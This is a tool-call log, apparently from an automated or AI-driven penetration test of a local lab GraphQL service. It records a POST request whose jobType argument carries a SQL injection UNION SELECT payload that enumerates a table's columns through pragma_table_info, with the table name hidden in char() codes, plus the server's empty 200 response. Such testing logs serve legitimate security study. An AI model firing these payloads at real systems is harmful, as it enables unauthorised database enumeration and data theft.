# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: union_pragma_table_info_column
- **Call ID**: 3IiaI474elUf4yb3vfOwpq6A6VW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'''' UNION SELECT 1,2,(SELECT group_concat(name) FROM pragma_table_info(char(106,111,98,115))),4-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (382 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 150

{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1,2,(SELECT group_concat(name) FROM pragma_table_info(char(106,111,98,115))),4-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 96ns, connect: 630.459µs, server: 8.918804ms, total: 9.807244ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] response packet [size:147] saved to /home/djx/yakit-projects/temp/http-response-1513445584.txt
[info] response packet (147 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:02:39 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}
``````````

## STDERR

(empty)
